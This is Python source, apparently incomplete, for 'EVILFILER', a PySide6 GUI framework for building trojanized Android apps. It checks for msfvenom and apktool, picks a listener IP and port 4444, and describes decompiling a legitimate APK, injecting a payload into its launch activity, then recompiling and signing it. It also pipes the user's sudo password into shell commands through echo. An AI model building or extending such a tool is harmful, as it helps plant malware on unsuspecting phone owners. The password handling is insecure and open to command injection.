import sys
import subprocess
import socket
import re
import platform
import os
from PySide6.QtWidgets import QApplication, QLabel, QWidget, QVBoxLayout, QPushButton, QGraphicsDropShadowEffect, QHBoxLayout, QPlainTextEdit, QSplitter, QFileDialog, QScrollArea, QInputDialog, QLineEdit, QProgressBar, QMessageBox
from PySide6.QtGui import QFont, QColor, QTextCharFormat
from PySide6.QtCore import Qt, QThread, Signal, QPropertyAnimation, QEasingCurve, QTimer

print("[*] Initializing EVILFILER GUI...")

# Detect platform
IS_WINDOWS = platform.system() == "Windows"
IS_LINUX = platform.system() == "Linux"
print(f"[*] Platform detected: {platform.system()}")


# Thread for network analysis
class NetworkAnalysisThread(QThread):
    finished = Signal(str, str)  # Emits (ip, port)
    start_spinner_signal = Signal()
    stop_spinner_signal = Signal()
    
    def run(self):
        try:
            self.start_spinner_signal.emit()  # Emit signal to start spinner in main thread
            # Get IP address
            ip = self.get_local_ip_threaded()
            
            # Scan for open port
            port = self.scan_open_ports_threaded()
            
            self.finished.emit(ip, port)
        except Exception as e:
            print(f"[!] Network analysis error: {str(e)}")
            self.finished.emit("192.168.1.1", "4444")
        finally:
            self.stop_spinner_signal.emit()  # Emit signal to stop spinner in main thread
    
    def get_local_ip_threaded(self):
        """Get IP address (threaded version)"""
        try:
            import subprocess
            import re
            
            if IS_WINDOWS:
                # Windows: use ipconfig
                result = subprocess.run("ipconfig", shell=True, capture_output=True, text=True, timeout=5)
                
                if result.returncode != 0:
                    return "192.168.1.1"
                
                # Parse ipconfig output
                lines = result.stdout.split('\n')
                for i, line in enumerate(lines):
                    # Look for "Wireless LAN adapter" or "Ethernet adapter"
                    if "Wireless LAN adapter" in line or "Ethernet adapter" in line:
                        # Check next few lines for IPv4 address
                        for j in range(i, min(i+10, len(lines))):
                            if "IPv4 Address" in lines[j]:
                                match = re.search(r'(\d+\.\d+\.\d+\.\d+)', lines[j])
                                if match:
                                    ip = match.group(1)
                                    if ip != "127.0.0.1" and not ip.startswith("169.254"):
                                        return ip
                
                return "192.168.1.1"
            else:
                # Linux: use 'ip a' command
                result = subprocess.run("ip a", shell=True, capture_output=True, text=True, timeout=5)
                
                if result.returncode != 0:
                    return "192.168.1.1"
                
                # Parse output
                lines = result.stdout.split('\n')
                current_interface = None
                
                for line in lines:
                    if re.match(r'^\d+:', line):
                        match = re.search(r'^\d+:\s+(\S+):', line)
                        if match:
                            current_interface = match.group(1)
                    
                    if current_interface and (current_interface.startswith('wlan') or current_interface.startswith('eth')):
                        if 'inet ' in line and 'inet6' not in line:
                            match = re.search(r'inet\s+(\d+\.\d+\.\d+\.\d+)', line)
                            if match:
                                ip = match.group(1)
                                if ip != "127.0.0.1":
                                    return ip
                
                return "192.168.1.1"
        except Exception as e:
            print(f"[!] Error in get_local_ip_threaded: {str(e)}")
            return "192.168.1.1"
    
    def scan_open_ports_threaded(self):
        """Scan for open port (threaded version)"""
        try:
            import socket
            
            # Try common ports
            for port in [4444, 4445, 5555, 8080, 8888]:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(0.5)
                    result = s.connect_ex(('localhost', port))
                    s.close()
                    if result != 0:  # Port is available
                        return str(port)
                except:
                    pass
            
            return "4444"
        except Exception as e:
            print(f"[!] Error in scan_open_ports_threaded: {str(e)}")
            return "4444"

# Thread for running commands
class CommandRunner(QThread):
    output_signal = Signal(str)
    finished_signal = Signal()
    start_spinner_signal = Signal()
    stop_spinner_signal = Signal()
    
    def __init__(self, command, password=None):
        super().__init__()
        self.command = command
        self.password = password
    
    def run(self):
        try:
            self.start_spinner_signal.emit()  # Emit signal to start spinner in main thread
            self.output_signal.emit("[*] Executing command...\n")
            
            # If password is provided and on Linux, prepend it for sudo commands
            if self.password and not IS_WINDOWS:
                # Replace sudo with echo password | sudo -S
                modified_command = self.command.replace('sudo ', f'echo "{self.password}" | sudo -S ')
                result = subprocess.run(modified_command, shell=True, capture_output=True, text=True)
            else:
                # Windows doesn't use sudo, run command directly
                result = subprocess.run(self.command, shell=True, capture_output=True, text=True)
            
            self.output_signal.emit(result.stdout)
            if result.returncode != 0:
                self.output_signal.emit(result.stderr)
            self.output_signal.emit("\n[+] Command completed!\n")
        except Exception as e:
            self.output_signal.emit(f"[!] Error: {str(e)}\n")
        finally:
            self.stop_spinner_signal.emit()  # Emit signal to stop spinner in main thread
            self.finished_signal.emit()

app = QApplication(sys.argv)

print("[*] Creating main window...")

window = QWidget()
window.setWindowTitle("EVILFILER")
window.resize(1600, 850)
window.setMinimumSize(1200, 600)

# Keep track of running threads to prevent garbage collection
running_threads = []
sudo_password = None
requirements_met = {
    'msfconsole': False,
    'msfvenom': False,
    'apktool': False
}

# Store IP and Port information
app_ip_address = ""
app_port = "4444"
selected_apk_path = ""
payload_output_path = ""

# Binding related variables
binding_in_progress = False
extracted_original_app = ""
extracted_payload_app = ""
final_merged_apk = ""

print("[*] Setting up layouts...")

# Left panel - content (will switch between welcome and build screens)
left_widget = QWidget()
left_layout = QVBoxLayout(left_widget)
left_layout.setContentsMargins(25, 20, 25, 20)
left_layout.setSpacing(15)

# ===== WELCOME SCREEN =====
welcome_widget = QWidget()
welcome_layout = QVBoxLayout(welcome_widget)
welcome_layout.setAlignment(Qt.AlignmentFlag.AlignCenter)
welcome_layout.setSpacing(20)

# Main title label
title = QLabel("EVILFILER")
title_font = QFont("Courier New", 56, QFont.Weight.Bold)
title.setFont(title_font)
title.setAlignment(Qt.AlignmentFlag.AlignCenter)
title.setStyleSheet("""
    color: #00ffcc;
    letter-spacing: 5px;
    font-weight: bold;
""")

# Add glow effect to title
glow_title = QGraphicsDropShadowEffect()
glow_title.setBlurRadius(20)
glow_title.setColor(QColor(0, 255, 204, 220))
glow_title.setOffset(0, 0)
title.setGraphicsEffect(glow_title)

# Subtitle label
subtitle = QLabel("Android Payload Injection Framework")
subtitle_font = QFont("Courier New", 12, QFont.Weight.Light)
subtitle.setFont(subtitle_font)
subtitle.setAlignment(Qt.AlignmentFlag.AlignCenter)
subtitle.setStyleSheet("""
    color: #00ff99;
    margin-top: 15px;
    letter-spacing: 2px;
    letter-spacing: 1px;
""")

welcome_layout.addWidget(title)
welcome_layout.addWidget(subtitle)

# ===== BUILD SCREEN =====
build_widget = QWidget()
build_layout = QVBoxLayout(build_widget)
build_layout.setContentsMargins(15, 15, 15, 15)
build_layout.setSpacing(10)

# Top panel with buttons
top_panel = QWidget()
top_panel_layout = QHBoxLayout(top_panel)
top_panel_layout.setContentsMargins(0, 0, 0, 0)
top_panel_layout.setSpacing(15)

check_req_btn = QPushButton("CHECK REQUIREMENTS")
check_req_btn.setFont(QFont("Courier New", 11, QFont.Weight.Bold))
check_req_btn.setFixedHeight(40)
check_req_btn.setStyleSheet("""
    QPushButton {
        background-color: #001a33;
        color: #00ffcc;
        border: 2px solid #00ffcc;
        border-radius: 3px;
        padding: 8px;
        font-weight: bold;
        letter-spacing: 1px;
    }
    QPushButton:hover {
        background-color: #00ffcc;
        color: #001a33;
    }
    QPushButton:pressed {
        background-color: #00cc99;
        color: #000000;
    }
""")

select_files_btn = QPushButton("SELECT FILES")
select_files_btn.setFont(QFont("Courier New", 11, QFont.Weight.Bold))
select_files_btn.setFixedHeight(40)
select_files_btn.setEnabled(False)  # Initially disabled
select_files_btn.setStyleSheet("""
    QPushButton {
        background-color: #001a33;
        color: #666666;
        border: 2px solid #444444;
        border-radius: 3px;
        padding: 8px;
        font-weight: bold;
        letter-spacing: 1px;
    }
    QPushButton:disabled {
        background-color: #0a0a0a;
        color: #444444;
        border: 2px solid #333333;
    }
""")

top_panel_layout.addWidget(check_req_btn)
top_panel_layout.addWidget(select_files_btn)
top_panel_layout.addStretch()

build_layout.addWidget(top_panel)

# Create a scroll area for content panels
content_scroll = QScrollArea()
content_scroll.setWidgetResizable(True)
content_scroll.setStyleSheet("""
    QScrollArea {
        background-color: #0a0d12;
        border: none;
    }
    QScrollBar:vertical {
        background-color: #0a0d12;
        border: 1px solid #00ffcc;
        width: 12px;
    }
    QScrollBar::handle:vertical {
        background-color: #00ffcc;
        border-radius: 6px;
    }
""")

# Container widget for all panels
content_container = QWidget()
content_layout = QVBoxLayout(content_container)
content_layout.setContentsMargins(0, 0, 0, 0)
content_layout.setSpacing(15)

# Panel for checking requirements (initially hidden)
check_req_panel = QWidget()
check_req_panel_layout = QVBoxLayout(check_req_panel)
check_req_panel_layout.setSpacing(10)

check_req_label = QLabel("⚙️ SYSTEM REQUIREMENTS")
check_req_label.setFont(QFont("Courier New", 13, QFont.Weight.Bold))
check_req_label.setStyleSheet("""
    color: #00ffcc;
    letter-spacing: 3px;
    padding: 8px;
    border-bottom: 2px solid #00ffcc;
""")

start_check_btn = QPushButton("START CHECKING")
start_check_btn.setFont(QFont("Courier New", 11, QFont.Weight.Bold))
start_check_btn.setFixedWidth(200)
start_check_btn.setFixedHeight(35)
start_check_btn.setStyleSheet(check_req_btn.styleSheet())

# Progress bar (initially hidden)
progress_bar = QProgressBar()
progress_bar.setFont(QFont("Courier New", 9))
progress_bar.setStyleSheet("""
    QProgressBar {
        border: 2px solid #00ffcc;
        border-radius: 3px;
        background-color: #0a0d12;
        text-align: center;
        color: #00ffcc;
        height: 25px;
    }
    QProgressBar::chunk {
        background-color: #00ffcc;
        border-radius: 2px;
    }
""")
progress_bar.setMinimum(0)
progress_bar.setMaximum(100)
progress_bar.setValue(0)
progress_bar.hide()

# Status message label (initially hidden)
status_message = QLabel("")
status_message.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
status_message.setStyleSheet("""
    color: #00ff99;
    padding: 10px;
    letter-spacing: 1px;
""")
status_message.setWordWrap(True)
status_message.hide()

check_req_panel_layout.addWidget(check_req_label)
check_req_panel_layout.addSpacing(5)
check_req_panel_layout.addWidget(start_check_btn)
check_req_panel_layout.addSpacing(8)
check_req_panel_layout.addWidget(progress_bar)
check_req_panel_layout.addWidget(status_message)
check_req_panel_layout.addSpacing(15)

content_layout.addWidget(check_req_panel)

# Panel for IP and Port configuration (initially hidden)
ip_port_panel = QWidget()
ip_port_layout = QVBoxLayout(ip_port_panel)
ip_port_layout.setSpacing(10)

ip_port_header = QLabel("🌐 NETWORK CONFIGURATION")
ip_port_header.setFont(QFont("Courier New", 13, QFont.Weight.Bold))
ip_port_header.setStyleSheet("""
    color: #00ffcc;
    letter-spacing: 3px;
    padding: 8px;
    border-bottom: 2px solid #00ffcc;
""")

# IP Address input
ip_label = QLabel("🌐 IP Address:")
ip_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
ip_label.setStyleSheet("color: #00ff99; letter-spacing: 1px;")

ip_input = QLineEdit()
ip_input.setPlaceholderText("e.g., 192.168.1.100")
ip_input.setFont(QFont("Courier New", 10))
ip_input.setFixedHeight(38)
ip_input.setStyleSheet("""
    QLineEdit {
        background-color: #050709;
        color: #00ffcc;
        border: 2px solid #00ffcc;
        border-radius: 5px;
        padding: 8px;
        selection-background-color: #00ffcc;
        selection-color: #000000;
    }
    QLineEdit:focus {
        border: 2px solid #00ff99;
        background-color: #0a0d12;
    }
""")

# Port input
port_label = QLabel("🔌 Port Number:")
port_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
port_label.setStyleSheet("color: #00ff99; letter-spacing: 1px;")

port_input = QLineEdit()
port_input.setPlaceholderText("4444")
port_input.setText("4444")
port_input.setFont(QFont("Courier New", 10))
port_input.setFixedHeight(38)
port_input.setStyleSheet(ip_input.styleSheet())

# Auto Analyze button
auto_analyze_btn = QPushButton("🚀 AUTO ANALYZE")
auto_analyze_btn.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
auto_analyze_btn.setFixedHeight(45)
auto_analyze_btn.setStyleSheet("""
    QPushButton {
        background: qlineargradient(x1: 0, y1: 0, x2: 1, y2: 1, stop: 0 #001a33, stop: 1 #003d4d);
        color: #00ffcc;
        border: 2px solid #00ffcc;
        border-radius: 3px;
        padding: 8px;
        font-weight: bold;
        letter-spacing: 1px;
    }
    QPushButton:hover {
        background-color: #00ffcc;
        color: #001a33;
    }
    QPushButton:pressed {
        background-color: #00cc99;
        color: #000000;
    }
""")

# Confirm button
confirm_network_btn = QPushButton("CONFIRM & CONTINUE")
confirm_network_btn.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
confirm_network_btn.setFixedHeight(40)
confirm_network_btn.setStyleSheet(auto_analyze_btn.styleSheet())

ip_port_layout.addWidget(ip_port_header)
ip_port_layout.addSpacing(5)
ip_port_layout.addWidget(ip_label)
ip_port_layout.addWidget(ip_input)
ip_port_layout.addSpacing(8)
ip_port_layout.addWidget(port_label)
ip_port_layout.addWidget(port_input)
ip_port_layout.addSpacing(8)
ip_port_layout.addWidget(auto_analyze_btn)
ip_port_layout.addWidget(confirm_network_btn)
ip_port_layout.addSpacing(15)
ip_port_layout.addSpacing(10)

content_layout.addWidget(ip_port_panel)
ip_port_panel.hide()

# Panel for APK building (initially hidden)
apk_build_panel = QWidget()
apk_build_layout = QVBoxLayout(apk_build_panel)
apk_build_layout.setSpacing(10)

apk_build_header = QLabel("📦 APK CONFIGURATION")
apk_build_header.setFont(QFont("Courier New", 13, QFont.Weight.Bold))
apk_build_header.setStyleSheet("""
    color: #00ffcc;
    letter-spacing: 3px;
    padding: 8px;
    border-bottom: 2px solid #00ffcc;
""")

# Payload name input
payload_name_label = QLabel("💾 Payload File Name:")
payload_name_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
payload_name_label.setStyleSheet("color: #00ff99; letter-spacing: 1px;")

payload_name_input = QLineEdit()
payload_name_input.setPlaceholderText("Enter payload name (e.g., payload.apk)")
payload_name_input.setText("payload.apk")
payload_name_input.setFont(QFont("Courier New", 10))
payload_name_input.setFixedHeight(35)
payload_name_input.setStyleSheet("""
    QLineEdit {
        background-color: #0a0d12;
        color: #00ffcc;
        border: 2px solid #00ffcc;
        border-radius: 3px;
        padding: 5px;
    }
    QLineEdit:focus {
        border: 2px solid #00ff99;
    }
""")

# Original APK selection
original_apk_label = QLabel("📦 Original APK File:")
original_apk_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
original_apk_label.setStyleSheet("color: #00ff99; letter-spacing: 1px;")

original_apk_display = QLabel("No file selected")
original_apk_display.setFont(QFont("Courier New", 9))
original_apk_display.setStyleSheet("color: #666666; padding: 5px;")
original_apk_display.setWordWrap(True)

select_apk_btn = QPushButton("SELECT APK FILE")
select_apk_btn.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
select_apk_btn.setFixedHeight(40)
select_apk_btn.setStyleSheet("""
    QPushButton {
        background-color: #001a33;
        color: #00ffcc;
        border: 2px solid #00ffcc;
        border-radius: 3px;
        padding: 8px;
        font-weight: bold;
        letter-spacing: 1px;
    }
    QPushButton:hover {
        background-color: #00ffcc;
        color: #001a33;
    }
    QPushButton:pressed {
        background-color: #00cc99;
        color: #000000;
    }
""")

# Start Building button (disabled initially)
start_building_payload_btn = QPushButton("⚡ START BUILDING")
start_building_payload_btn.setFont(QFont("Courier New", 11, QFont.Weight.Bold))
start_building_payload_btn.setFixedHeight(45)
start_building_payload_btn.setEnabled(False)
start_building_payload_btn.setStyleSheet("""
    QPushButton {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #00ffcc, stop:1 #00ff99);
        color: #001a33;
        border: 2px solid #00ffcc;
        border-radius: 5px;
        padding: 10px;
        font-weight: bold;
        letter-spacing: 2px;
    }
    QPushButton:hover {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #00ff99, stop:1 #00ffcc);
        color: #000000;
    }
    QPushButton:pressed {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #009966, stop:1 #008855);
    }
    QPushButton:disabled {
        background-color: #0a0a0a;
        color: #444444;
        border: 2px solid #333333;
    }
""")

apk_build_layout.addWidget(apk_build_header)
apk_build_layout.addSpacing(5)
apk_build_layout.addWidget(payload_name_label)
apk_build_layout.addWidget(payload_name_input)
apk_build_layout.addSpacing(8)
apk_build_layout.addWidget(original_apk_label)
apk_build_layout.addWidget(original_apk_display)
apk_build_layout.addSpacing(8)
apk_build_layout.addWidget(select_apk_btn)
apk_build_layout.addSpacing(5)
apk_build_layout.addWidget(start_building_payload_btn)
apk_build_layout.addSpacing(15)

content_layout.addWidget(apk_build_panel)
apk_build_panel.hide()

# ===== BINDING PANEL (NEW) =====
binding_panel = QWidget()
binding_layout = QVBoxLayout(binding_panel)
binding_layout.setSpacing(10)

binding_header = QLabel("⚡ APK BINDING & INJECTION")
binding_header.setFont(QFont("Courier New", 13, QFont.Weight.Bold))
binding_header.setStyleSheet("""
    color: #00ffcc;
    letter-spacing: 3px;
    padding: 8px;
    border-bottom: 2px solid #00ffcc;
""")

binding_status_label = QLabel("📊 Status: Ready to bind payload into your APK")
binding_status_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
binding_status_label.setStyleSheet("color: #ffffff; padding: 12px; background-color: #00ffcc; border-radius: 5px; color: #001a33; letter-spacing: 0.5px;")
binding_status_label.setWordWrap(True)

binding_info_label = QLabel("""
📌 This process will:
 • 🔓 Decompile your original APK
 • 🔓 Decompile the generated payload
 • 🎯 Extract the launch activity
 • 💉 Inject the payload into the launch activity
 • 📂 Copy malicious payload classes
 • 🔨 Recompile your APK with injected payload
""")
binding_info_label.setFont(QFont("Courier New", 9))
binding_info_label.setStyleSheet("""
    color: #00ffcc;
    background-color: #0a0a0a;
    padding: 15px;
    border: 1px solid #00ffcc;
    border-radius: 3px;
    line-height: 1.6;
""")
binding_info_label.setAlignment(Qt.AlignmentFlag.AlignLeft | Qt.AlignmentFlag.AlignTop)
binding_info_label.setWordWrap(True)

# Start Binding button
start_binding_btn = QPushButton("🔗 START BINDING")
start_binding_btn.setFont(QFont("Courier New", 11, QFont.Weight.Bold))
start_binding_btn.setFixedHeight(45)
start_binding_btn.setEnabled(False)
start_binding_btn.setStyleSheet("""
    QPushButton {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #ff6b6b, stop:1 #ff5544);
        color: #ffffff;
        border: 2px solid #ff6b6b;
        border-radius: 5px;
        padding: 10px;
        font-weight: bold;
        letter-spacing: 2px;
    }
    QPushButton:hover {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #ff5544, stop:1 #ff6b6b);
        color: #ffffff;
    }
    QPushButton:pressed {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #cc3333, stop:1 #dd4444);
    }
    QPushButton:disabled {
        background-color: #0a0a0a;
        color: #444444;
        border: 2px solid #333333;
    }
""")

binding_progress_label = QLabel("⏳ Processing: 0%")
binding_progress_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
binding_progress_label.setStyleSheet("color: #00ffcc; padding: 8px; letter-spacing: 1px;")

binding_layout.addWidget(binding_header)
binding_layout.addSpacing(5)
binding_layout.addWidget(binding_status_label)
binding_layout.addSpacing(8)
binding_layout.addWidget(binding_info_label)
binding_layout.addSpacing(8)
binding_layout.addWidget(start_binding_btn)
binding_layout.addSpacing(5)
binding_layout.addWidget(binding_progress_label)
binding_layout.addSpacing(15)

content_layout.addWidget(binding_panel)

# ===== SIGNING PANEL (NEW) =====
signing_panel = QWidget()
signing_layout = QVBoxLayout(signing_panel)
signing_layout.setSpacing(10)

signing_header = QLabel("🔐 APK SIGNING & INSTALLATION")
signing_header.setFont(QFont("Courier New", 13, QFont.Weight.Bold))
signing_header.setStyleSheet("""
    color: #00ffcc;
    letter-spacing: 3px;
    padding: 8px;
    border-bottom: 2px solid #00ffcc;
""")

signing_status_label = QLabel("📋 Status: Ready to sign your APK")
signing_status_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
signing_status_label.setStyleSheet("color: #ffffff; padding: 12px; background-color: #00ffcc; border-radius: 5px; color: #001a33; letter-spacing: 0.5px;")
signing_status_label.setWordWrap(True)

signing_info_label = QLabel("""
🔑 Signing Process:
 • 🔨 Generate keystore (if not exists)
 • 📝 Sign the merged APK with jarsigner
 • ✅ Verify APK signature
 • 📦 Create installable APK ready for device
""")
signing_info_label.setFont(QFont("Courier New", 9))
signing_info_label.setStyleSheet("""
    color: #00ffcc;
    background-color: #0a0a0a;
    padding: 15px;
    border: 1px solid #00ffcc;
    border-radius: 3px;
    line-height: 1.6;
""")
signing_info_label.setAlignment(Qt.AlignmentFlag.AlignLeft | Qt.AlignmentFlag.AlignTop)
signing_info_label.setWordWrap(True)

# Start Signing button
start_signing_btn = QPushButton("🔐 START SIGNING")
start_signing_btn.setFont(QFont("Courier New", 11, QFont.Weight.Bold))
start_signing_btn.setFixedHeight(45)
start_signing_btn.setEnabled(False)
start_signing_btn.setStyleSheet("""
    QPushButton {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #9933ff, stop:1 #6600ff);
        color: #ffffff;
        border: 2px solid #9933ff;
        border-radius: 5px;
        padding: 10px;
        font-weight: bold;
        letter-spacing: 2px;
    }
    QPushButton:hover {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #6600ff, stop:1 #9933ff);
        color: #ffffff;
    }
    QPushButton:pressed {
        background: qlineargradient(x1:0, y1:0, x2:1, y2:0, stop:0 #4400cc, stop:1 #5500dd);
    }
    QPushButton:disabled {
        background-color: #0a0a0a;
        color: #444444;
        border: 2px solid #333333;
    }
""")

signing_progress_label = QLabel("⏳ Ready to sign...")
signing_progress_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
signing_progress_label.setStyleSheet("color: #00ffcc; padding: 8px; letter-spacing: 1px;")

signing_layout.addWidget(signing_header)
signing_layout.addSpacing(5)
signing_layout.addWidget(signing_status_label)
signing_layout.addSpacing(8)
signing_layout.addWidget(signing_info_label)
signing_layout.addSpacing(8)
signing_layout.addWidget(start_signing_btn)
signing_layout.addSpacing(5)
signing_layout.addWidget(signing_progress_label)
signing_layout.addSpacing(15)

content_layout.addWidget(signing_panel)
signing_panel.hide()
content_layout.addStretch()

# Set the content container as the scroll area widget
content_scroll.setWidget(content_container)

# Add scroll area to build layout
build_layout.addWidget(content_scroll)

# ===== LOGS PANEL =====
right_widget = QWidget()
right_layout = QVBoxLayout(right_widget)
right_layout.setContentsMargins(20, 20, 20, 20)
right_layout.setSpacing(10)

logs_label = QLabel("SYSTEM LOGS")
logs_label_font = QFont("Courier New", 12, QFont.Weight.Bold)
logs_label.setFont(logs_label_font)
logs_label.setStyleSheet("color: #00ffcc; letter-spacing: 2px;")

logs_display = QPlainTextEdit()
logs_display.setReadOnly(True)
logs_display.setFont(QFont("Courier New", 8.5))
logs_display.setStyleSheet("""
    QPlainTextEdit {
        background-color: #000000;
        background-image: url(data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAYAAABytg0kAAAAGXRFWHRTb2Z0d2FyZQBBZG9iZSBJbWFnZVJlYWR5ccllPAAAABZJREFUeNpi+v//PwMDA4P/DAwAAAD//wMAW+cIRgAAAABJRU5ErkJggg==);
        color: #00ff99;
        border: 2px solid #00ffcc;
        border-radius: 5px;
        padding: 12px;
        line-height: 1.5;
        margin: 0px;
    }
    QScrollBar:vertical {
        background-color: #0a0d12;
        border: 1px solid #00ffcc;
        width: 14px;
        margin: 0px;
    }
    QScrollBar::handle:vertical {
        background-color: #00ffcc;
        border-radius: 7px;
        min-height: 20px;
    }
    QScrollBar::handle:vertical:hover {
        background-color: #00ff99;
        border-radius: 7px;
    }
    QScrollBar::add-line:vertical {
        border: none;
        background: none;
    }
    QScrollBar::sub-line:vertical {
        border: none;
        background: none;
    }
""")

# Add initial logs
initial_logs = """╔══════════════════════════════════════════════════════╗
║          EVILFILER v1.0 - Initialized                 ║
╚══════════════════════════════════════════════════════╝

[+] System initialized successfully
[+] Core modules loaded
[+] Scanner activated
[+] Logger ready
[+] Awaiting user input...

"""

logs_display.setPlainText(initial_logs)

right_layout.addWidget(logs_label)
right_layout.addWidget(logs_display)

# ===== FOOTER =====
footer_widget = QWidget()
footer_widget.setFixedHeight(50)
footer_widget.setStyleSheet("""
    QWidget {
        background-color: #050709;
        border-top: 2px solid #00ffcc;
    }
""")

footer_layout = QHBoxLayout(footer_widget)
footer_layout.setContentsMargins(30, 0, 30, 0)
footer_layout.setSpacing(20)

# Loading spinner (bottom left)
loading_spinner_label = QLabel("⠋")
loading_spinner_label.setFont(QFont("Courier New", 14, QFont.Weight.Bold))
loading_spinner_label.setStyleSheet("color: #00ffcc;")
loading_spinner_label.setAlignment(Qt.AlignmentFlag.AlignCenter)
loading_spinner_label.setFixedWidth(30)
loading_spinner_label.hide()  # Hidden by default

# Spinner animation frames (braille spinner)
spinner_frames = ['⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏']
current_spinner_frame = 0

# Create spinner timer in main thread
spinner_timer = QTimer()

def animate_spinner():
    """Animate the spinner frame"""
    global current_spinner_frame
    current_spinner_frame = (current_spinner_frame + 1) % len(spinner_frames)
    loading_spinner_label.setText(spinner_frames[current_spinner_frame])

# Connect the animation function
spinner_timer.timeout.connect(animate_spinner)

def start_processing():
    """Start the loading spinner"""
    global current_spinner_frame
    current_spinner_frame = 0
    loading_spinner_label.setText(spinner_frames[0])
    loading_spinner_label.show()
    spinner_timer.start(100)  # Update every 100ms

def stop_processing():
    """Stop the loading spinner"""
    spinner_timer.stop()
    loading_spinner_label.hide()

def connect_spinner_to_runner(runner):
    """Connect spinner signals to a CommandRunner instance"""
    runner.start_spinner_signal.connect(start_processing)
    runner.stop_spinner_signal.connect(stop_processing)

# IP Label with icon-like prefix
footer_ip_label = QLabel("🌐 IP: Not Set")
footer_ip_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
footer_ip_label.setStyleSheet("""
    color: #000000;
    background: qlineargradient(x1: 0, y1: 0, x2: 1, y2: 0, stop: 0 #00ffcc, stop: 1 #00ff99);
    padding: 8px 20px;
    border: 2px solid #00ff99;
    border-radius: 5px;
    min-width: 200px;
    font-weight: bold;
""")
footer_ip_label.setAlignment(Qt.AlignmentFlag.AlignCenter)

# Port Label with icon-like prefix
footer_port_label = QLabel("🔌 PORT: 4444")
footer_port_label.setFont(QFont("Courier New", 10, QFont.Weight.Bold))
footer_port_label.setStyleSheet("""
    color: #000000;
    background: qlineargradient(x1: 0, y1: 0, x2: 1, y2: 0, stop: 0 #00ffcc, stop: 1 #00ff99);
    padding: 8px 20px;
    border: 2px solid #00ff99;
    border-radius: 5px;
    min-width: 150px;
    font-weight: bold;
""")
footer_port_label.setAlignment(Qt.AlignmentFlag.AlignCenter)

# Add a spacer to push items to the left
footer_layout.addWidget(loading_spinner_label)
footer_layout.addStretch()
footer_layout.addWidget(footer_ip_label)
footer_layout.addWidget(footer_port_label)

# Payload path label
footer_payload_label = QLabel("📁 Payload: Not Built")
footer_payload_label.setFont(QFont("Courier New", 9, QFont.Weight.Bold))
footer_payload_label.setStyleSheet("""
    color: #000000;
    background: qlineargradient(x1: 0, y1: 0, x2: 1, y2: 0, stop: 0 #00ffcc, stop: 1 #00ff99);
    padding: 8px 20px;
    border: 2px solid #00ff99;
    border-radius: 5px;
    min-width: 250px;
    font-weight: bold;
""")
footer_payload_label.setAlignment(Qt.AlignmentFlag.AlignCenter)

footer_layout.addWidget(footer_payload_label)
footer_layout.addStretch()

# Builder credit and educational notice
footer_credit_label = QLabel("⚡ Built by: Mr-AshishKSingh | ⚠️ Educational Purpose Only")
footer_credit_label.setFont(QFont("Courier New", 8, QFont.Weight.Bold))
footer_credit_label.setStyleSheet("""
    color: #00ffcc;
    padding: 5px 15px;
    font-weight: bold;
""")
footer_credit_label.setAlignment(Qt.AlignmentFlag.AlignCenter)
footer_layout.addWidget(footer_credit_label)

# Create main vertical layout for window
window_main_layout = QVBoxLayout()
window.setLayout(window_main_layout)

# Create splitter and add panels
splitter = QSplitter(Qt.Orientation.Horizontal)
splitter.addWidget(left_widget)
splitter.addWidget(right_widget)
splitter.setStretchFactor(0, 1)
splitter.setStretchFactor(1, 1)

window_main_layout.addWidget(splitter)
window_main_layout.addWidget(footer_widget)

# Add welcome screen to left layout
left_layout.addWidget(welcome_widget)

# Create a stacked view reference for switching screens
current_screen = "welcome"

# Button click handlers
start_building_btn = QPushButton("START BUILDING")
start_building_btn.setFont(QFont("Courier New", 13, QFont.Weight.Bold))
start_building_btn.setFixedSize(240, 55)
start_building_btn.setStyleSheet("""
    QPushButton {
        background: qlineargradient(x1: 0, y1: 0, x2: 1, y2: 1, stop: 0 #001a33, stop: 1 #003d4d);
        color: #00ffcc;
        border: 2px solid #00ffcc;
        border-radius: 5px;
        padding: 10px;
        font-weight: bold;
        letter-spacing: 2px;
        font-size: 13px;
    }
    QPushButton:hover {
        background: qlineargradient(x1: 0, y1: 0, x2: 1, y2: 1, stop: 0 #00ffcc, stop: 1 #00cc99);
        color: #000000;
        border: 2px solid #00ff99;
    }
    QPushButton:pressed {
        background: #003d4d;
        color: #00ffcc;
        border: 2px solid #00ff99;
    }
""")

glow_button = QGraphicsDropShadowEffect()
glow_button.setBlurRadius(15)
glow_button.setColor(QColor(0, 255, 204, 180))
glow_button.setOffset(0, 0)
start_building_btn.setGraphicsEffect(glow_button)

welcome_layout.addWidget(start_building_btn, alignment=Qt.AlignmentFlag.AlignCenter)

def append_colored_log(message, color="#00ff99"):
    """Append colored text to logs display"""
    cursor = logs_display.textCursor()
    cursor.movePosition(cursor.MoveOperation.End)
    
    # Create text format with color
    fmt = cursor.blockFormat()
    char_fmt = cursor.charFormat()
    char_fmt.setForeground(QColor(color))
    
    cursor.insertText(message, char_fmt)
    logs_display.setTextCursor(cursor)

def filter_and_log(output_text):
    """Filter sensitive command info from output before logging"""
    if not output_text or not output_text.strip():
        return
    
